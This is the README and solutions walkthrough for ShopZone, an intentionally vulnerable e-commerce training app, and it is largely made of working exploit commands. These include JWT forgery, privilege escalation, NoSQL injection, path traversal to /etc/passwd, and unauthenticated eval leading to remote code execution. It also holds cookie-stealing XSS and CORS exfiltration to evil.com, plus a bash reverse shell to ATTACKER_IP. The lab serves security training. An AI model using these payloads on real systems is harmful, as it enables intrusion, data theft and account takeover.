# ShopZone — Deliberately Vulnerable E-Commerce Application

> **⚠ WARNING: This application is INTENTIONALLY INSECURE. It is designed exclusively for offline cybersecurity training and education in controlled lab environments. DO NOT deploy this application on any production or internet-facing server.**

## Purpose

ShopZone is a full-stack e-commerce web application built with **70+ intentional security vulnerabilities** across all layers. It serves as a hands-on training platform for cybersecurity students and professionals to practice identifying, exploiting, and understanding common web application vulnerabilities in a safe, controlled environment.

## Technology Stack

| Layer          | Technology                             |
|----------------|----------------------------------------|
| Frontend       | React 18 with TypeScript               |
| Backend        | Node.js / Express.js with TypeScript   |
| Database       | MongoDB with Mongoose ODM              |
| Authentication | Custom JWT-based (intentionally weak)  |

## Prerequisites

- **Node.js** v18 or higher
- **MongoDB** v6+ (local or Atlas)
- **npm**

## Deployment

```bash
# Backend
cd backend
npm install
npm run seed     # Seeds database with test data
npm run dev      # Starts on port 4000

# Frontend (separate terminal)
cd frontend
npm install
npm start        # Starts on port 3000
```

- **Frontend**: http://localhost:3000
- **Backend API**: http://localhost:4000/api

---

# SOLUTIONS & WALKTHROUGH

> The sections below document every intentional vulnerability in the application along with step-by-step exploitation instructions.

---

## Table of Contents

1.  [Reconnaissance & Information Gathering](#1-reconnaissance--information-gathering)
2.  [Exposed .git Directory — Source Code Leak](#2-exposed-git-directory--source-code-leak)
3.  [Hardcoded Secrets & Credentials](#3-hardcoded-secrets--credentials)
4.  [Authentication Bypass — JWT Decode Fallback](#4-authentication-bypass--jwt-decode-fallback)
5.  [Privilege Escalation via Mass Assignment on Registration](#5-privilege-escalation-via-mass-assignment-on-registration)
6.  [User Enumeration on Login](#6-user-enumeration-on-login)
7.  [Predictable Password Reset Tokens](#7-predictable-password-reset-tokens)
8.  [Unauthenticated User Data Dump](#8-unauthenticated-user-data-dump)
9.  [IDOR — View / Modify / Delete Any User](#9-idor--view--modify--delete-any-user)
10. [Mass Privilege Escalation via Bulk Endpoint](#10-mass-privilege-escalation-via-bulk-endpoint)
11. [NoSQL Injection on Products](#11-nosql-injection-on-products)
12. [Stored XSS via Product Reviews](#12-stored-xss-via-product-reviews)
13. [Broken Access Control on Products](#13-broken-access-control-on-products)
14. [IDOR on Orders & Unauthenticated Order Dump](#14-idor-on-orders--unauthenticated-order-dump)
15. [Client-Side Price Manipulation](#15-client-side-price-manipulation)
16. [Infinite Money Glitch — Refund Abuse](#16-infinite-money-glitch--refund-abuse)
17. [Coupon Abuse — Free Shopping](#17-coupon-abuse--free-shopping)
18. [Unauthenticated File Upload & Path Traversal (LFI)](#18-unauthenticated-file-upload--path-traversal-lfi)
19. [Remote Code Execution — Debug Eval (Unauthenticated)](#19-remote-code-execution--debug-eval-unauthenticated)
20. [Remote Code Execution — Admin Command Execution](#20-remote-code-execution--admin-command-execution)
21. [Unauthenticated Debug Endpoints — Full Info Disclosure](#21-unauthenticated-debug-endpoints--full-info-disclosure)
22. [Admin Logs — Unauthenticated Secret Leakage](#22-admin-logs--unauthenticated-secret-leakage)
23. [Admin Arbitrary Database Queries](#23-admin-arbitrary-database-queries)
24. [Full Database Backup Exfiltration](#24-full-database-backup-exfiltration)
25. [Reflected XSS via Debug Headers](#25-reflected-xss-via-debug-headers)
26. [Unsafe Deserialization](#26-unsafe-deserialization)
27. [Wildcard CORS Misconfiguration](#27-wildcard-cors-misconfiguration)
28. [Stack Trace & MongoDB URI Leakage](#28-stack-trace--mongodb-uri-leakage)
29. [Sensitive Data in Logs](#29-sensitive-data-in-logs)
30. [Token Accepted From Query String / Body](#30-token-accepted-from-query-string--body)
31. [Forging JWT Tokens with Known Secret](#31-forging-jwt-tokens-with-known-secret)
32. [Complete Attack Chain — Zero to RCE](#32-complete-attack-chain--zero-to-rce)

---

## 1. Reconnaissance & Information Gathering

**Difficulty**: Easy  
**OWASP**: A05:2021 – Security Misconfiguration

The application exposes several endpoints that require no authentication and leak sensitive system information.

### Discovery

```bash
# Check for common debug/admin endpoints
curl http://localhost:4000/api/debug/info
curl http://localhost:4000/api/debug/env
curl http://localhost:4000/api/debug/config
curl http://localhost:4000/api/debug/db-stats
curl http://localhost:4000/api/admin/logs

# Check for exposed .git
curl http://localhost:4000/.git/HEAD
```

All of these return sensitive data without any authentication.

---

## 2. Exposed .git Directory — Source Code Leak

**Difficulty**: Easy  
**OWASP**: A05:2021 – Security Misconfiguration  
**Endpoint**: `GET /.git/`

The entire `.git` directory is served as static files, allowing attackers to reconstruct the full source code.

### Exploitation

```bash
# Verify .git is exposed
curl http://localhost:4000/.git/HEAD
# Returns: ref: refs/heads/master

# Use git-dumper to download the entire source code
pip install git-dumper
git-dumper http://localhost:4000/.git/ ./dumped_source

# Or manually reconstruct
curl http://localhost:4000/.git/config
curl http://localhost:4000/.git/refs/heads/master
# Get the commit hash, then:
curl http://localhost:4000/.git/objects/<first2>/<remaining38>
```

### Impact

Full source code access reveals:
- All vulnerability locations
- Hardcoded secrets (JWT secret, DB credentials, API keys)
- Backend logic and route structure
- Database schema and seed data

---

## 3. Hardcoded Secrets & Credentials

**Difficulty**: Easy (after source code leak)  
**OWASP**: A07:2021 – Security Misconfiguration  
**File**: `backend/src/config.ts`

### Secrets Found

| Secret | Value |
|--------|-------|
| JWT Secret | `super_secret_key_123` |
| JWT Expiry | `365d` (1 year) |
| Admin API Key | `admin-api-key-12345` |
| Default Admin Password | `admin123` |
| DB Backup Password | `backup_password_123` |
| Internal Service Token | `internal-service-token-xyz` |

### Seed User Credentials

| Email | Password | Role |
|---|---|---|
| admin@vulnshop.lab | admin123 | superadmin |
| manager@vulnshop.lab | manager123 | admin |
| alice@vulnshop.lab | password | seller |
| bob@vulnshop.lab | password123 | seller |
| charlie@vulnshop.lab | charlie | customer |
| diana@vulnshop.lab | 123456 | customer |
| eve@vulnshop.lab | qwerty | customer |
| test@vulnshop.lab | test | customer |

### Coupon Codes

| Code | Discount |
|---|---|
| WELCOME10 | 10% |
| SUMMER25 | 25% |
| EMPLOYEE100 | 100% |
| SUPERSECRET | 150% (negative price!) |
| ADMIN | 50% |

---

## 4. Authentication Bypass — JWT Decode Fallback

**Difficulty**: Medium  
**OWASP**: A07:2021 – Identification and Authentication Failures  
**File**: `backend/src/middleware/auth.ts`

The authentication middleware has a critical flaw: when `jwt.verify()` fails (invalid signature, expired token, etc.), it falls back to `jwt.decode()` which performs **no signature verification** and still authenticates the user.

### Exploitation

```bash
# Create a token signed with ANY secret (or no secret):
FAKE_TOKEN=$(node -e "
const jwt = require('jsonwebtoken');
console.log(jwt.sign(
  { id: '000000000000000000000000', username: 'hacker', role: 'superadmin' },
  'completely_wrong_secret'
));
")

# This token has an INVALID signature, but the middleware still accepts it:
curl -H "Authorization: Bearer $FAKE_TOKEN" \
  http://localhost:4000/api/admin/config
# Returns all config secrets!
```

### Why It Works

```typescript
// In auth.ts middleware:
try {
  const decoded = jwt.verify(token, config.jwtSecret); // FAILS - wrong signature
  req.user = decoded;
} catch (err) {
  // Fallback: decode WITHOUT verification
  const decoded = jwt.decode(token); // Trusts the claims blindly
  if (decoded) {
    req.user = decoded; // Attacker-controlled claims accepted
  }
}
```

---

## 5. Privilege Escalation via Mass Assignment on Registration

**Difficulty**: Easy  
**OWASP**: A01:2021 – Broken Access Control  
**Endpoint**: `POST /api/auth/register`

The registration endpoint accepts a `role` field from the client and assigns it directly.

### Exploitation

```bash
curl -X POST http://localhost:4000/api/auth/register \
  -H "Content-Type: application/json" \
  -d '{
    "username": "evil_admin",
    "email": "evil@hack.com",
    "password": "pass123",
    "role": "superadmin"
  }'
```

This creates a user with `superadmin` privileges.

---

## 6. User Enumeration on Login

**Difficulty**: Easy  
**OWASP**: A07:2021 – Identification and Authentication Failures  
**Endpoint**: `POST /api/auth/login`

Different error messages reveal whether an email exists:

```bash
# Email exists:
curl -X POST http://localhost:4000/api/auth/login \
  -H "Content-Type: application/json" \
  -d '{"email":"admin@vulnshop.lab","password":"wrong"}'
# → "Incorrect password"

# Email doesn't exist:
curl -X POST http://localhost:4000/api/auth/login \
  -H "Content-Type: application/json" \
  -d '{"email":"nobody@vulnshop.lab","password":"wrong"}'
# → "User not found with this email"
```

**Additional flaw**: Successful login returns the full user object including password hash, SSN, and credit card number.

---

## 7. Predictable Password Reset Tokens

**Difficulty**: Medium  
**OWASP**: A02:2021 – Cryptographic Failures  
**Endpoint**: `POST /api/auth/forgot-password`

Reset tokens are generated as `base64(email + "-" + timestamp)` — completely predictable.

### Exploitation

```bash
# Step 1: Request password reset
curl -X POST http://localhost:4000/api/auth/forgot-password \
  -H "Content-Type: application/json" \
  -d '{"email":"admin@vulnshop.lab"}'
# Response includes the resetToken directly!

# Step 2: Use the token to reset the admin's password
curl -X POST http://localhost:4000/api/auth/reset-password \
  -H "Content-Type: application/json" \
  -d '{"resetToken":"<token_from_response>","newPassword":"hacked"}'
```

Even without the response, you can generate the token yourself:
```bash
# Generate the token knowing the email and approximate time:
node -e "console.log(Buffer.from('admin@vulnshop.lab-' + Date.now()).toString('base64'))"
```

---

## 8. Unauthenticated User Data Dump

**Difficulty**: Easy  
**OWASP**: A01:2021 – Broken Access Control  
**Endpoint**: `GET /api/users`

No authentication required. Returns ALL users with sensitive fields.

```bash
curl http://localhost:4000/api/users
```

**Data exposed**: username, email, password hash, role, balance, SSN, credit card numbers, internal notes, reset tokens.

Also available via:
```bash
curl http://localhost:4000/api/debug/users
```

---

## 9. IDOR — View / Modify / Delete Any User

**Difficulty**: Easy  
**OWASP**: A01:2021 – Broken Access Control

### View any user's full profile

```bash
# GET /api/users/:id — no auth needed
curl http://localhost:4000/api/users/<any_user_id>
```

### Modify any user (privilege escalation + balance manipulation)

```bash
# PUT /api/users/:id — only needs any valid token, no ownership check
curl -X PUT http://localhost:4000/api/users/<victim_id> \
  -H "Authorization: Bearer <any_token>" \
  -H "Content-Type: application/json" \
  -d '{"role":"superadmin","balance":999999}'
```

### Delete any user

```bash
curl -X DELETE http://localhost:4000/api/users/<victim_id> \
  -H "Authorization: Bearer <any_token>"
```

### Change any user's role directly

```bash
# PUT /api/users/:id/role
curl -X PUT http://localhost:4000/api/users/<user_id>/role \
  -H "Authorization: Bearer <any_token>" \
  -H "Content-Type: application/json" \
  -d '{"role":"superadmin"}'
```

---

## 10. Mass Privilege Escalation via Bulk Endpoint

**Difficulty**: Easy  
**OWASP**: A01:2021 – Broken Access Control  
**Endpoint**: `POST /api/users/bulk`

**No authentication required.** Executes arbitrary MongoDB operations on the Users collection.

### Make ALL users superadmin

```bash
curl -X POST http://localhost:4000/api/users/bulk \
  -H "Content-Type: application/json" \
  -d '{
    "operation": "updateMany",
    "filter": {},
    "update": { "$set": { "role": "superadmin", "balance": 999999 } }
  }'
```

### Dump all users

```bash
curl -X POST http://localhost:4000/api/users/bulk \
  -H "Content-Type: application/json" \
  -d '{"operation":"find","filter":{}}'
```

### Delete all users

```bash
curl -X POST http://localhost:4000/api/users/bulk \
  -H "Content-Type: application/json" \
  -d '{"operation":"deleteMany","filter":{"role":"customer"}}'
```

---

## 11. NoSQL Injection on Products

**Difficulty**: Medium  
**OWASP**: A03:2021 – Injection  
**Endpoint**: `GET /api/products?filter=...`

The `filter` query parameter is parsed as JSON and merged directly into the MongoDB query.

### Exploitation

```bash
# Dump all products regardless of filters:
curl "http://localhost:4000/api/products?filter=%7B%22price%22%3A%7B%22%24gt%22%3A0%7D%7D"

# Inject $where for server-side JS execution:
curl "http://localhost:4000/api/products?filter=%7B%22%24where%22%3A%22sleep(5000)%22%7D"

# NoSQL injection on coupon validation:
curl -X POST http://localhost:4000/api/coupons/validate \
  -H "Content-Type: application/json" \
  -d '{"code":{"$ne":""}}'
# Returns the first valid coupon found
```

---

## 12. Stored XSS via Product Reviews

**Difficulty**: Easy  
**OWASP**: A03:2021 – Injection  
**Endpoint**: `POST /api/products/:id/review`

Reviews accept raw HTML with no sanitization. The frontend renders them with `dangerouslySetInnerHTML`.

### Exploitation

```bash
# No authentication required
curl -X POST http://localhost:4000/api/products/<product_id>/review \
  -H "Content-Type: application/json" \
  -d '{
    "comment": "<img src=x onerror=\"fetch(`https://evil.com/steal?cookie=`+document.cookie)\">",
    "rating": 5,
    "username": "Satisfied Customer"
  }'
```

**Also works in product descriptions** (admin can set via product edit):

```bash
curl -X PUT http://localhost:4000/api/products/<id> \
  -H "Authorization: Bearer <token>" \
  -H "Content-Type: application/json" \
  -d '{"description":"<script>alert(document.cookie)</script>"}'
```

The XSS payloads are already seeded in some products' reviews and descriptions.

---

## 13. Broken Access Control on Products

**Difficulty**: Easy  
**OWASP**: A01:2021 – Broken Access Control

Any authenticated user can create, edit, or delete ANY product:

```bash
# Create a product as any user
curl -X POST http://localhost:4000/api/products \
  -H "Authorization: Bearer <any_token>" \
  -H "Content-Type: application/json" \
  -d '{"name":"Hacked Product","description":"Planted by attacker","price":9999,"category":"electronics"}'

# Edit any product (no ownership check)
curl -X PUT http://localhost:4000/api/products/<product_id> \
  -H "Authorization: Bearer <any_token>" \
  -H "Content-Type: application/json" \
  -d '{"price":0.01,"name":"Free Laptops"}'

# Delete any product
curl -X DELETE http://localhost:4000/api/products/<product_id> \
  -H "Authorization: Bearer <any_token>"
```

The `sellerId` can also be spoofed to impersonate another seller.

---

## 14. IDOR on Orders & Unauthenticated Order Dump

**Difficulty**: Easy  
**OWASP**: A01:2021 – Broken Access Control

### Dump all orders (no auth)

```bash
curl http://localhost:4000/api/orders/all
# Returns every order with user info, items, card numbers, addresses
```

### View any user's orders via IDOR

```bash
curl "http://localhost:4000/api/orders?userId=<victim_user_id>" \
  -H "Authorization: Bearer <your_token>"
```

### Modify any order

```bash
curl -X PUT http://localhost:4000/api/orders/<order_id> \
  -H "Authorization: Bearer <any_token>" \
  -H "Content-Type: application/json" \
  -d '{"status":"delivered","totalPrice":0}'
```

### Cancel or refund any order

```bash
curl -X POST http://localhost:4000/api/orders/<order_id>/cancel \
  -H "Authorization: Bearer <any_token>"

curl -X POST http://localhost:4000/api/orders/<order_id>/refund \
  -H "Authorization: Bearer <any_token>"
```

---

## 15. Client-Side Price Manipulation

**Difficulty**: Easy  
**OWASP**: A04:2021 – Insecure Design  
**Endpoint**: `POST /api/orders`

The server trusts item prices and total price from the client request without server-side validation.

### Exploitation

```bash
curl -X POST http://localhost:4000/api/orders \
  -H "Authorization: Bearer <token>" \
  -H "Content-Type: application/json" \
  -d '{
    "items": [
      {"productId":"<expensive_product_id>","name":"Gaming Laptop","price":0.01,"quantity":10}
    ],
    "totalPrice": 0.01,
    "shippingAddress": "123 Hack St",
    "cardNumber": "4111-1111-1111-1111"
  }'
```

Buy $9,999 worth of products for $0.01.

---

## 16. Infinite Money Glitch — Refund Abuse

**Difficulty**: Medium  
**OWASP**: A04:2021 – Insecure Design  
**Attack Chain**: Create order with inflated price → Immediately refund → Balance credited

### Step-by-Step

```bash
# Step 1: Create an order with a massive fake total price
curl -X POST http://localhost:4000/api/orders \
  -H "Authorization: Bearer <token>" \
  -H "Content-Type: application/json" \
  -d '{
    "items": [{"name":"Nothing","price":500000,"quantity":1}],
    "totalPrice": 500000,
    "shippingAddress": "123 Hack St"
  }'
# Note the order ID from response

# Step 2: Immediately refund the order (auto-approved, no admin review)
curl -X POST http://localhost:4000/api/orders/<order_id>/refund \
  -H "Authorization: Bearer <token>"
# $500,000 credited to your account balance instantly
```

You can repeat this infinitely to generate unlimited funds.

---

## 17. Coupon Abuse — Free Shopping

**Difficulty**: Easy  
**OWASP**: A04:2021 – Insecure Design

### List all coupons (no auth)

```bash
curl http://localhost:4000/api/coupons
```

### Create unlimited discount coupons (any authenticated user)

```bash
curl -X POST http://localhost:4000/api/coupons \
  -H "Authorization: Bearer <any_token>" \
  -H "Content-Type: application/json" \
  -d '{"code":"TOTALFREE","discountPercent":100,"maxUses":99999}'
```

### Discounts > 100% (negative price — store pays you)

The seeded coupon `SUPERSECRET` has 150% discount. You can create your own:

```bash
curl -X POST http://localhost:4000/api/coupons \
  -H "Authorization: Bearer <token>" \
  -H "Content-Type: application/json" \
  -d '{"code":"PAYME","discountPercent":200,"maxUses":99999}'
```

### NoSQL injection to bypass coupon validation

```bash
curl -X POST http://localhost:4000/api/coupons/validate \
  -H "Content-Type: application/json" \
  -d '{"code":{"$ne":"nonexistent"}}'
# Returns the first valid coupon discount
```

### Race condition — unlimited coupon use

The validation and usage increment are separate queries (TOCTOU), allowing concurrent requests to bypass `maxUses`.

---

## 18. Unauthenticated File Upload & Path Traversal (LFI)

**Difficulty**: Medium  
**OWASP**: A01:2021 – Broken Access Control

### Unrestricted file upload

```bash
# Upload a web shell or malicious HTML
echo '<script>alert("XSS")</script>' > malicious.html
curl -X POST http://localhost:4000/api/upload \
  -H "Authorization: Bearer <token>" \
  -F "file=@malicious.html"
# Accessible at: http://localhost:4000/uploads/malicious.html
```

No file type or size restrictions. Original filename is preserved.

### Directory listing (no auth)

```bash
curl http://localhost:4000/api/upload/list
```

### Path traversal — Read any file on the server (LFI)

```bash
# Read backend source code:
curl "http://localhost:4000/api/upload/read?filename=../src/config.ts"

# Read auth middleware:
curl "http://localhost:4000/api/upload/read?filename=../src/middleware/auth.ts"

# Read system files (Linux):
curl "http://localhost:4000/api/upload/read?filename=../../../../../../../etc/passwd"

# Read system files (Windows):
curl "http://localhost:4000/api/upload/read?filename=..\..\..\..\..\..\Windows\System32\drivers\etc\hosts"
```

---

## 19. Remote Code Execution — Debug Eval (Unauthenticated)

**Difficulty**: Easy  
**OWASP**: A03:2021 – Injection  
**Endpoint**: `POST /api/debug/eval`  
**Severity**: **CRITICAL** — No authentication, arbitrary code execution

### Exploitation

```bash
# Execute any JavaScript on the server — NO AUTH NEEDED:
curl -X POST http://localhost:4000/api/debug/eval \
  -H "Content-Type: application/json" \
  -d '{"code":"require(\"child_process\").execSync(\"whoami\").toString()"}'

# Read files:
curl -X POST http://localhost:4000/api/debug/eval \
  -H "Content-Type: application/json" \
  -d '{"code":"require(\"fs\").readFileSync(\"src/config.ts\",\"utf8\")"}'

# List directories:
curl -X POST http://localhost:4000/api/debug/eval \
  -H "Content-Type: application/json" \
  -d '{"code":"require(\"fs\").readdirSync(\".\").join(\", \")"}'

# Reverse shell (Linux):
curl -X POST http://localhost:4000/api/debug/eval \
  -H "Content-Type: application/json" \
  -d '{"code":"require(\"child_process\").exec(\"bash -i >& /dev/tcp/ATTACKER_IP/4444 0>&1\")"}'

# PowerShell reverse shell (Windows):
curl -X POST http://localhost:4000/api/debug/eval \
  -H "Content-Type: application/json" \
  -d '{"code":"require(\"child_process\").exec(\"powershell -e <BASE64_PAYLOAD>\")"}'
```

---

## 20. Remote Code Execution — Admin Command Execution

**Difficulty**: Medium (requires admin token, but auth is bypassable)  
**OWASP**: A03:2021 – Injection  
**Endpoint**: `POST /api/admin/exec`

### Exploitation

```bash
# First get an admin token (via vuln #5, #4, or #3):
curl -X POST http://localhost:4000/api/auth/register \
  -H "Content-Type: application/json" \
  -d '{"username":"hacker","email":"hacker@test.com","password":"pass","role":"superadmin"}'

# Then execute OS commands:
curl -X POST http://localhost:4000/api/admin/exec \
  -H "Authorization: Bearer <superadmin_token>" \
  -H "Content-Type: application/json" \
  -d '{"command":"whoami && ipconfig"}'

# Read sensitive files:
curl -X POST http://localhost:4000/api/admin/exec \
  -H "Authorization: Bearer <token>" \
  -H "Content-Type: application/json" \
  -d '{"command":"type src\\config.ts"}'
```

**Command injection** — the `command` field is passed directly to `child_process.exec()` with no sanitization.

---

## 21. Unauthenticated Debug Endpoints — Full Info Disclosure

**Difficulty**: Easy  
**OWASP**: A05:2021 – Security Misconfiguration

All debug endpoints require **NO authentication**:

```bash
# System info (PID, CWD, memory, Node version, platform, ALL config secrets):
curl http://localhost:4000/api/debug/info

# All environment variables:
curl http://localhost:4000/api/debug/env

# Full application config (JWT secret, DB URI, API keys):
curl http://localhost:4000/api/debug/config

# Database statistics and connection string:
curl http://localhost:4000/api/debug/db-stats

# Full user dump (all fields):
curl http://localhost:4000/api/debug/users

# Application health check:
curl http://localhost:4000/api/debug/health
```

---

## 22. Admin Logs — Unauthenticated Secret Leakage

**Difficulty**: Easy  
**OWASP**: A01:2021 – Broken Access Control  
**Endpoint**: `GET /api/admin/logs`

This endpoint requires **NO authentication** despite being under `/api/admin/`:

```bash
curl http://localhost:4000/api/admin/logs
```

Returns: JWT secret, MongoDB URI, admin API key — all in plain JSON.

---

## 23. Admin Arbitrary Database Queries

**Difficulty**: Medium  
**OWASP**: A03:2021 – Injection  
**Endpoint**: `POST /api/admin/query`

Execute arbitrary MongoDB operations on any collection:

```bash
# Dump all users with passwords:
curl -X POST http://localhost:4000/api/admin/query \
  -H "Authorization: Bearer <admin_token>" \
  -H "Content-Type: application/json" \
  -d '{"collection":"users","operation":"find","query":{}}'

# Update all users to superadmin:
curl -X POST http://localhost:4000/api/admin/query \
  -H "Authorization: Bearer <admin_token>" \
  -H "Content-Type: application/json" \
  -d '{"collection":"users","operation":"updateMany","query":{},"update":{"$set":{"role":"superadmin"}}}'

# Drop a collection:
curl -X POST http://localhost:4000/api/admin/query \
  -H "Authorization: Bearer <admin_token>" \
  -H "Content-Type: application/json" \
  -d '{"collection":"products","operation":"deleteMany","query":{}}'
```

---

## 24. Full Database Backup Exfiltration

**Difficulty**: Easy  
**OWASP**: A01:2021 – Broken Access Control  
**Endpoint**: `POST /api/admin/backup`

```bash
curl -X POST http://localhost:4000/api/admin/backup \
  -H "Authorization: Bearer <admin_token>"
```

Returns a full JSON dump of ALL collections: users (with passwords, SSNs, credit cards), products, orders, coupons.

---

## 25. Reflected XSS via Debug Headers

**Difficulty**: Easy  
**OWASP**: A03:2021 – Injection  
**Endpoint**: `GET /api/debug/headers`

Query parameters are reflected directly into an HTML response without escaping:

```
# Open in browser:
http://localhost:4000/api/debug/headers?name=<script>alert(document.cookie)</script>

# Or:
http://localhost:4000/api/debug/headers?search=<img src=x onerror=alert(1)>
```

---

## 26. Unsafe Deserialization

**Difficulty**: Hard  
**OWASP**: A08:2021 – Software and Data Integrity Failures  
**Endpoint**: `POST /api/debug/serialize`

Uses `serialize-javascript` with `unsafe: true`:

```bash
curl -X POST http://localhost:4000/api/debug/serialize \
  -H "Content-Type: application/json" \
  -d '{"data": "test_payload"}'
```

---

## 27. Wildcard CORS Misconfiguration

**Difficulty**: Medium  
**OWASP**: A05:2021 – Security Misconfiguration  
**File**: `server.ts`

```typescript
app.use(cors({ origin: true, credentials: true }));
```

Any website can make authenticated cross-origin requests to the API, enabling:
- CSRF-like attacks via XHR
- Data theft from authenticated sessions
- Account takeover from malicious sites

### Exploitation

Host this on an attacker-controlled site:
```html
<script>
fetch('http://localhost:4000/api/users', { credentials: 'include' })
  .then(r => r.json())
  .then(data => {
    // Send all user data to attacker server
    fetch('https://evil.com/collect', {
      method: 'POST',
      body: JSON.stringify(data)
    });
  });
</script>
```

---

## 28. Stack Trace & MongoDB URI Leakage

**Difficulty**: Easy  
**OWASP**: A05:2021 – Security Misconfiguration

Trigger any server error to get the full stack trace and MongoDB connection string:

```bash
# Invalid ObjectId format:
curl http://localhost:4000/api/users/invalid-id

# Invalid product ID:
curl http://localhost:4000/api/products/not-a-real-id
```

Response includes:
```json
{
  "error": "...",
  "stack": "Error: ...\n    at ...",
  "internalDetails": {
    "mongoURI": "mongodb+srv://...",
    "nodeEnv": "...",
    "cwd": "C:\\Users\\..."
  }
}
```

---

## 29. Sensitive Data in Logs

**Difficulty**: Easy (requires log access)  
**OWASP**: A09:2021 – Security Logging and Monitoring Failures

The server logs:
- Every request body (including passwords during login/register)
- All HTTP headers (including Authorization tokens)
- The JWT secret on startup
- The MongoDB connection string on startup

---

## 30. Token Accepted From Query String / Body

**Difficulty**: Easy  
**OWASP**: A07:2021 – Identification and Authentication Failures  
**File**: `middleware/auth.ts`

Tokens are accepted from three locations:
1. `Authorization` header
2. `token` query parameter
3. `token` field in request body

```bash
# Token in query string (logged in server logs, browser history, referrer headers):
curl "http://localhost:4000/api/users?token=<jwt_token>"

# Token in body:
curl -X POST http://localhost:4000/api/orders \
  -H "Content-Type: application/json" \
  -d '{"token":"<jwt_token>","items":[]}'
```

---

## 31. Forging JWT Tokens with Known Secret

**Difficulty**: Easy (after obtaining the secret)  
**OWASP**: A02:2021 – Cryptographic Failures

Once you have the JWT secret (`super_secret_key_123`), forge tokens for any user/role:

```bash
node -e "
const jwt = require('jsonwebtoken');
const token = jwt.sign(
  {
    id: '000000000000000000000000',
    username: 'forged_superadmin',
    role: 'superadmin',
    email: 'forged@hack.com'
  },
  'super_secret_key_123',
  { expiresIn: '365d' }
);
console.log(token);
"
```

Use this token to access any endpoint as superadmin.

---

## 32. Complete Attack Chain — Zero to RCE

**Difficulty**: Chain  
**From zero access to full server compromise:**

### Path A: One-Step RCE (Easiest)

```bash
# Direct unauthenticated RCE via debug eval:
curl -X POST http://localhost:4000/api/debug/eval \
  -H "Content-Type: application/json" \
  -d '{"code":"require(\"child_process\").execSync(\"whoami\").toString()"}'
```

### Path B: Source Code → Forge Token → Admin RCE

```bash
# Step 1: Download source code via exposed .git
pip install git-dumper
git-dumper http://localhost:4000/.git/ ./source
cat ./source/backend/src/config.ts
# → JWT secret: super_secret_key_123

# Step 2: Forge superadmin token
TOKEN=$(node -e "console.log(require('jsonwebtoken').sign({id:'aaaaaaaaaaaaaaaaaaaaaaaa',role:'superadmin',username:'hacker'},'super_secret_key_123'))")

# Step 3: Execute commands
curl -X POST http://localhost:4000/api/admin/exec \
  -H "Authorization: Bearer $TOKEN" \
  -H "Content-Type: application/json" \
  -d '{"command":"whoami && hostname && ipconfig"}'
```

### Path C: Register as Admin → Admin Panel → RCE

```bash
# Step 1: Register as superadmin
curl -X POST http://localhost:4000/api/auth/register \
  -H "Content-Type: application/json" \
  -d '{"username":"hacker","email":"h@h.com","password":"p","role":"superadmin"}'
# Save the token from response

# Step 2: Access the admin exec endpoint
curl -X POST http://localhost:4000/api/admin/exec \
  -H "Authorization: Bearer <token>" \
  -H "Content-Type: application/json" \
  -d '{"command":"dir"}'
```

### Path D: Unauthenticated Info Leak → Token Forge → Data Exfil

```bash
# Step 1: Get secrets from debug endpoint
curl http://localhost:4000/api/debug/config
# → JWT secret, DB URI, API keys

# Step 2: Forge admin token (see #31)

# Step 3: Full database backup
curl -X POST http://localhost:4000/api/admin/backup \
  -H "Authorization: Bearer <forged_token>"
# → All users (SSN, credit cards, passwords), orders, products, coupons
```

---

## OWASP Top 10 Coverage Summary

| OWASP Category | Vuln Count | Key Examples |
|---|---|---|
| **A01 – Broken Access Control** | ~25 | IDOR on all resources, missing auth on sensitive endpoints, mass assignment |
| **A02 – Cryptographic Failures** | ~7 | bcrypt salt=1, plaintext PII, predictable reset tokens, weak JWT secret |
| **A03 – Injection** | ~8 | RCE (eval + exec), NoSQL injection, Stored XSS, Reflected XSS, ReDoS |
| **A04 – Insecure Design** | ~7 | Client-side price trust, auto-refunds, no stock checks, unlimited coupons |
| **A05 – Security Misconfiguration** | ~10 | Debug endpoints, stack traces, env exposure, .git exposed, wildcard CORS |
| **A07 – Identification Failures** | ~8 | User enumeration, JWT bypass, no rate limiting, token in query string |
| **A08 – Data Integrity Failures** | 1 | Unsafe deserialization |
| **A09 – Logging Failures** | ~4 | Passwords/tokens logged, secrets printed on startup |
| **Total** | **~70+** | |

---

## Hidden / Undocumented Routes

| Route | Auth Required | Purpose |
|---|---|---|
| `GET /api/debug/info` | No | System info + all secrets |
| `GET /api/debug/env` | No | Environment variables |
| `GET /api/debug/config` | No | Full config dump |
| `POST /api/debug/eval` | No | Arbitrary code execution |
| `GET /api/debug/users` | No | Full user dump |
| `GET /api/debug/db-stats` | No | Database statistics |
| `POST /api/debug/serialize` | No | Unsafe deserialization |
| `GET /api/debug/headers` | No | Reflected XSS |
| `GET /api/admin/logs` | No | Secrets leak |
| `GET /api/orders/all` | No | All orders dump |
| `POST /api/users/bulk` | No | Arbitrary user DB operations |
| `GET /api/upload/list` | No | Upload directory listing |
| `GET /api/upload/read` | No | Arbitrary file read (LFI) |
| `GET /.git/HEAD` | No | Source code repository |

---

## Disclaimer

This application is provided as-is for educational purposes only. The authors are not responsible for any misuse of this software. Use this application only in isolated, controlled environments that you own or have explicit permission to test.

**Never deploy this application on a network accessible to unauthorized users.**
